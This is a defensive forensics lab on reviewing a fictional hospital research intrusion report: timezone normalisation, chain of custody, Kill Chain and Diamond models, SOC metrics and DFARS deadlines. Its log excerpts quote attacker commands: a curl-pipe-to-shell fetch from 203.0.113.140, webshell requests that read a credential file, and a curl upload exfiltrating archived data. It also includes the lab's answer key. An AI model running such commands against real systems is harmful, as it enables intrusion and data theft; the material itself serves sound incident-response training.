# Lab 05-10 — Multi-Stage Intrusion Case Review: Timezones, Evidence, Models, Metrics and CMMC Reporting

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-05-10-multi-stage-intrusion-case-review` |
| Track / Module | Security — CCNA Cybersecurity — [05 Security Policies and Procedures](../../README.md) |
| Level | 3 Advanced |
| Difficulty | Expert |
| Estimated time | 240 minutes |
| Platforms | Any OS with Python 3 (no VMs needed) |
| Requirements | Python 3 (standard library) — free |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 5.2, 5.3, 5.4.a–d, 5.5.a–d, 5.6.a–d, 5.10, 5.11 |
| Validation status | Static review — `case_audit.py` was run on the bundled synthetic case (section 10) |

## 1. Objective

- Review a complete incident as the second-line (quality) analyst and decide whether its report can be sent.
- Verify evidence integrity and chain of custody before relying on any source.
- Normalise sources with different clock conventions (local time without offset, UTC, +01:00, epoch) into one timeline.
- Identify patient zero, the adversary's path and scope; express it in the Cyber Kill Chain and the Diamond Model.
- Recompute SOC metrics with correct definitions, and the DFARS 252.204-7012 / CMMC reporting deadline.
- Correct the stakeholder list and the lessons learned so that post-incident activity fixes root causes.

## 2. Scenario

Harbor Health Partners (fictional) runs a DoD-funded research enclave that stores Controlled
Unclassified Information (CUI) on `file02`; the contract includes DFARS 252.204-7012, so CMMC practices
apply to the enclave. Incident IR-2026-038 is closed and a junior analyst wrote the draft report
([`data/case/draft-report.json`](data/case/draft-report.json)). Before the CISO signs it and the
company reports to the DoD, you review the case folder ([`data/case/`](data/case/evidence-manifest.csv)).
**The draft contains twelve errors.** Find them, prove each with evidence, and produce the corrected facts.

CMDB extract for the case:

| Host | Address | Zone | Notes |
|---|---|---|---|
| rp01 | 172.20.40.20 (public NAT 198.51.100.20) | DMZ | Research portal, PHP, nginx |
| ws-0161 | 172.20.41.61 | Research enclave | Workstation of r.chen |
| file02 | 172.20.41.30 | Research enclave | Share `cui-projects` (CUI) |

## 3. Required Devices

| Device | Role | Suggested image | Licence | Qty |
|---|---|---|---|---|
| SOC01 | Reviewer workstation | Any OS with Python 3.10+ | Free | 1 |

## 4. Topology

```mermaid
flowchart LR
    ADV["203.0.113.140<br/>adversary infrastructure"] -->|"443 via NAT 198.51.100.20"| RP01["rp01 172.20.40.20<br/>DMZ portal"]
    RP01 -->|"3389 rule dmz-to-research-rdp-TEMP"| WS["ws-0161 172.20.41.61<br/>research enclave"]
    WS -->|"445"| FS["file02 172.20.41.30<br/>CUI share"]
    WS -->|"443 upload 885 MB"| ADV
    FW["edge firewall<br/>clock America/Chicago"] -.- RP01
```

## 5. IP Addressing Table

| Entity | Address | Source that shows it |
|---|---|---|
| rp01 | 172.20.40.20 / NAT 198.51.100.20 | firewall, web log, EDR |
| ws-0161 | 172.20.41.61 | firewall, Windows Security, proxy, EDR |
| file02 | 172.20.41.30 | Windows Security (UNC path) |
| Adversary | 203.0.113.140 (RFC 5737) | all sources |

## 6. VLAN Table

| Zone | Subnet | Note |
|---|---|---|
| DMZ | 172.20.40.0/24 | Internet-facing services |
| Research enclave (CUI) | 172.20.41.0/24 | DFARS/CMMC scope |

## 7. Configuration Files

| File | Clock convention | Content |
|---|---|---|
| [data/case/sources/fw-edge.log](data/case/sources/fw-edge.log) | America/Chicago, **no offset** in the lines | Edge firewall allow/deny |
| [data/case/sources/web-rp01.log](data/case/sources/web-rp01.log) | UTC | nginx access log of rp01 |
| [data/case/sources/edr.jsonl](data/case/sources/edr.jsonl) | ISO 8601 with +01:00 (EDR console region) | EDR telemetry and alert |
| [data/case/sources/winsec-ws0161.csv](data/case/sources/winsec-ws0161.csv) | UTC | Windows Security 4624/4688/4634 |
| [data/case/sources/proxy.log](data/case/sources/proxy.log) | Epoch seconds | Proxy upload |
| [data/case/evidence-manifest.csv](data/case/evidence-manifest.csv) | — | Hashes and custody references at collection |
| [data/case/ir-milestones.csv](data/case/ir-milestones.csv) | UTC | Case milestones |
| [data/case/draft-report.json](data/case/draft-report.json) | — | The draft under review |
| [scripts/case_audit.py](scripts/case_audit.py) | — | Integrity check, normaliser, fact computation, claim comparison |

## 8. Implementation Steps

**Task 1 — Read the draft and the sources by hand first (20 min).** List every claim in the draft and mark
the ones you can already doubt (hint: compare `detected_utc` and `contained_utc`).

**Task 2 — Evidence before analysis (5.6.b, 5.6.c).**

```bash
python3 scripts/case_audit.py data/case --fw-offset=-06:00 | sed -n '/== 1/,/== 2/p'
```

`proxy.log` no longer matches its collection hash (someone "cleaned" it), and `web-rp01.log` has no custody record.
Decide for each: can it be used, and how? (Re-export from the original source or a backup with a new custody
entry; describe the edit; never present an altered copy as the original.)

**Task 3 — Timeline normalisation (5.3, 5.4.b).** Run the full audit. Then run it *without* `--fw-offset` and see how
the firewall events move six hours into the previous evening and the "first malicious activity" jumps. Record the
offset of every source in the report's method section. Why is the EDR alert 10:12 in the console but 09:12 UTC?

**Task 4 — Patient zero and scope (5.4.b, 5.10).** From the timeline, show that rp01 was compromised at 02:40 UTC
and ws-0161 was reached only at 03:20 through the temporary firewall rule `dmz-to-research-rdp-TEMP`. Scope: rp01,
ws-0161, the r.chen account (its credential was probably in `/etc/rp01/app.ini`, read at 02:43), file02's
`cui-projects` share, 884 736 211 bytes uploaded.

**Task 5 — Models (5.10).** Correct the draft's Kill Chain map and complete the Diamond: add rp01 and file02/CUI to
the victim vertex, the temporary RDP rule as an *enabling* condition, and pivot on 203.0.113.140 (scanner, webshell
operator, C2 and exfil endpoint are the same address — one activity thread).

**Task 6 — Metrics (5.11).** Use the organisation's definitions (lab 05-06): TTD from the first observed adversary
activity, containment when *every* affected host is contained. The milestone file says ws-0161 was isolated at
10:05 but rp01 only at 10:40 — so contained = 10:40 UTC. Recompute TTD, TTR, TTC and time to control.

**Task 7 — Stakeholders and reporting (5.5.a–d).** DFARS 252.204-7012 requires a rapid report to the DoD within
72 hours of *discovery* and preservation of images of affected systems for at least 90 days from the report. Compute
the deadline from discovery (09:12:44 UTC), not containment. Add the missing stakeholders: research data owner/PI,
the DoD report (DIBNet) and the contracting officer path, privacy officer (to confirm no PHI was involved).

**Task 8 — Lessons learned (5.4.d).** Replace "user should use a stronger password" with root causes and owners:
unrestricted upload flaw on rp01 (vulnerability management), temporary DMZ→enclave RDP rule never removed
(configuration/change management), credential stored in an application file on a DMZ host, seven-hour detection
gap (EDR saw `php-fpm → sh → curl | sh` but raised no alert), egress from the enclave to arbitrary Internet hosts.

**Task 9 — Write the corrected report summary** (one page, NIST phases as headings) and list the twelve errors.

### Success criteria (measurable)

| # | Criterion |
|---|---|
| 1 | All twelve draft errors listed with the evidence line that disproves each (answer key in section 11) |
| 2 | Corrected metrics: TTD 7 h 02 min 46 s, TTR 7 min 16 s, TTC 1 h 27 min 16 s, time to control 1 d 8 h 47 min 16 s |
| 3 | DFARS rapid-report deadline 2026-12-17T09:12:44Z and image preservation of rp01 and ws-0161 for 90 days |
| 4 | Every source's clock convention written in the method section |
| 5 | Both evidence problems handled with a documented decision |

## 9. Verification

| Check | Evidence | Proves |
|---|---|---|
| Evidence | Decisions for `proxy.log` and `web-rp01.log` | 5.6.b, 5.6.c |
| Timeline | 17 UTC events, offsets documented | 5.3, 5.6.a |
| Patient zero / scope | rp01 → ws-0161 → file02, bytes | 5.4.b, 5.10 |
| Models | Corrected Kill Chain, completed Diamond with pivot | 5.10 |
| Metrics | Four corrected values | 5.11 |
| Stakeholders / CMMC | Corrected list and deadline | 5.2, 5.5.a–d |
| Lessons | Five root causes with owners | 5.4.d |

## 10. Expected Output

Actual output of `python3 scripts/case_audit.py data/case --fw-offset=-06:00`:

```text
== 1. Evidence integrity and custody ==
  edr.jsonl            ok (COC-302)
  fw-edge.log          ok (COC-301)
  proxy.log            HASH MISMATCH (COC-304)
  web-rp01.log         NO CUSTODY RECORD
  winsec-ws0161.csv    ok (COC-303)

== 2. Normalised timeline (UTC) ==
  2026-12-14T02:09:58Z  firewall        deny tcp 203.0.113.140:41001 -> 198.51.100.20:22 rule=default
  2026-12-14T02:11:02Z  firewall        allow tcp 203.0.113.140:41022 -> 198.51.100.20:443 rule=dmz-https nat=172.20.40.20
  2026-12-14T02:11:02Z  web rp01        203.0.113.140 "GET /portal/login HTTP/1.1" 200 "lab-scanner"
  2026-12-14T02:11:40Z  firewall        allow tcp 203.0.113.140:41090 -> 198.51.100.20:443 rule=dmz-https nat=172.20.40.20
  2026-12-14T02:40:17Z  web rp01        203.0.113.140 "POST /portal/upload.php HTTP/1.1" 200 "Mozilla/5.0"
  2026-12-14T02:41:05Z  web rp01        203.0.113.140 "GET /portal/uploads/img.php?c=id HTTP/1.1" 200 "Mozilla/5.0"
  2026-12-14T02:43:30Z  web rp01        203.0.113.140 "GET /portal/uploads/img.php?c=cat+/etc/rp01/app.ini HTTP/1.1" 200 "Mozilla/5.
  2026-12-14T02:55:12Z  edr rp01        sh -c curl -s http://203.0.113.140/k.sh | sh
  2026-12-14T02:56:40Z  edr rp01        k.sh
  2026-12-14T03:20:13Z  firewall        allow tcp 172.20.40.20:51544 -> 172.20.41.61:3389 rule=dmz-to-research-rdp-TEMP
  2026-12-14T03:20:15Z  winsec ws-0161  4624 CORP\r.chen Logon type 10 (RemoteInteractive) from 172.20.40.20
  2026-12-14T03:24:51Z  winsec ws-0161  4688 CORP\r.chen New process C:\Program Files\7-Zip\7z.exe a C:\PerfLogs\d.7z \\file02\cui-p
  2026-12-14T04:05:30Z  winsec ws-0161  4688 CORP\r.chen New process C:\Windows\System32\curl.exe -T C:\PerfLogs\d.7z https://203.0.
  2026-12-14T04:05:41Z  firewall        allow tcp 172.20.41.61:50311 -> 203.0.113.140:443 rule=research-web-out
  2026-12-14T04:05:41Z  proxy           172.20.41.61 POST https://203.0.113.140/u 200 bytes_out=884736211
  2026-12-14T04:07:30Z  winsec ws-0161  4634 CORP\r.chen Logoff type 10
  2026-12-14T09:12:44Z  edr ws-0161     Archive created in C:\PerfLogs by interactive user

== 3. Computed facts ==
  first_malicious_activity_utc   2026-12-14T02:09:58Z
  patient_zero                   rp01
  detected_utc                   2026-12-14T09:12:44Z
  contained_utc                  2026-12-14T10:05:00Z
  dfars_cmmc_report_due_utc      2026-12-17T09:12:44Z
  time to detect                 7:02:46
  time to respond                0:07:16
  time to contain                0:52:16  (milestone note: check every affected host)
  time to control                1 day, 8:47:16

== 4. Draft report claims vs computed facts ==
  first_malicious_activity_utc   WRONG (draft: 2026-12-14T03:20:15Z)
  patient_zero                   WRONG (draft: ws-0161)
  detected_utc                   WRONG (draft: 2026-12-14T10:12:44Z)
  contained_utc                  ok
  dfars_cmmc_report_due_utc      WRONG (draft: 2026-12-17T10:05:00Z)
  sanity                         draft says contained (2026-12-14T10:05:00Z) before detected (2026-12-14T10:12:44Z)
  key evidence proxy.log         HASH MISMATCH (COC-304)
  key evidence web-rp01.log      NO CUSTODY RECORD
```

Note that the tool accepts `contained_utc` because it reads the milestone file literally — the human review in
Task 6 shows it is wrong (rp01 was isolated at 10:40).

Actual effect of omitting the offset (`python3 scripts/case_audit.py data/case`):

```text
  first_malicious_activity_utc   2026-12-13T20:09:58Z
  ...
  time to detect                 13:02:46
```

## 11. Troubleshooting Scenarios

Answer key — the twelve errors in the draft:

| # | Draft claim | Error | Evidence | Correction |
|---|---|---|---|---|
| 1 | `patient_zero: ws-0161` | First host *alerted*, not first host *compromised* | web log 02:40:17, EDR rp01 02:55:12 | rp01 |
| 2 | `first_malicious_activity 03:20:15Z` | Started at the lateral movement | firewall 02:09:58 (after offset) | 2026-12-14T02:09:58Z |
| 3 | `detected 10:12:44Z` | EDR +01:00 read as UTC | `edr.jsonl` alert `10:12:44+01:00` | 09:12:44Z |
| 4 | `contained 10:05:00Z` | Only one of two hosts contained | milestone note "rp01 taken offline 10:40" | 10:40:00Z |
| 5 | Kill Chain: beacon = delivery | C2 traffic is command and control | EDR `beacon every 300 s` | command-and-control |
| 6 | `time_to_detect: 6 h 52 min 29 s` | Inherits errors 2 and 3 (03:20:15 → 10:12:44) | recomputed from corrected times | 7 h 02 min 46 s |
| 7 | Diamond victim: ws-0161, r.chen | Incomplete | firewall, web log, 4688 UNC path | add rp01, file02 `cui-projects` (CUI) |
| 8 | Stakeholders | Missing data owner/PI, DoD report, contracting officer, privacy officer check | Contract scope (CUI) | add them with times |
| 9 | DFARS due `2026-12-17T10:05Z` | Counted from containment | DFARS: 72 h from discovery | 2026-12-17T09:12:44Z |
| 10 | Key evidence `proxy.log` | Altered after collection | hash mismatch COC-304 | re-export original; firewall line 04:05:41 corroborates |
| 11 | Key evidence `web-rp01.log` | No custody record | manifest | collect from rp01 image with new custody entry |
| 12 | Lessons learned: password only | Symptom, not root cause | Task 8 | five root causes with owners |

Additional faults to inject when repeating the lab:

**Fault A — wrong offset sign.** Run with `--fw-offset=+06:00`: the firewall now shows the RDP connection *after* the
4624 log-on by twelve hours. *Lesson:* a cause cannot follow its effect; use a known shared event (the 02:11:02 scan
line appears in both the firewall and web logs) to verify offsets.

**Fault B — tampering detection disabled.** Copy the manifest and replace the proxy hash with the current one. The
audit now reports `ok` — the manifest itself must be protected (hash recorded on the custody form, lab 05-05).

## 12. Final Solution

Corrected facts: patient zero rp01; first adversary activity 2026-12-14T02:09:58Z; detected 09:12:44Z; contained
10:40:00Z; controlled 2026-12-15T18:00:00Z; TTD 7 h 02 min 46 s; TTR 7 min 16 s; TTC 1 h 27 min 16 s; time to control
1 d 8 h 47 min 16 s; DFARS rapid report due 2026-12-17T09:12:44Z, images of rp01 and ws-0161 preserved ≥ 90 days.
Kill Chain: recon (scan 02:09–02:11), delivery/exploitation (upload.php 02:40), installation (webshell, k.sh),
C2 (beacon), actions on objectives (RDP pivot, 7z of CUI, upload). Diamond: adversary unknown; capability webshell,
k.sh, 7-Zip, curl; infrastructure 203.0.113.140; victim rp01, r.chen/ws-0161, file02 CUI.

## 13. Lessons Learned

- Review evidence integrity *before* reading content; an altered copy is a liability even when its content is true.
- Every timestamp needs a known offset; verify offsets with an event seen by two sources.
- The first alert is rarely patient zero; walk backwards along the adversary's infrastructure.
- Contractual and regulatory clocks (DFARS 72 h) start at discovery — know which event is "discovery" in your plan.
- Lessons learned must name process failures (vulnerability, change, credential and detection management), not users.

## 14. Cleanup and Reset

No VMs or network objects were created. Delete your notes and any copies of `data/case` used for the faults;
`git checkout -- data/` restores the originals.
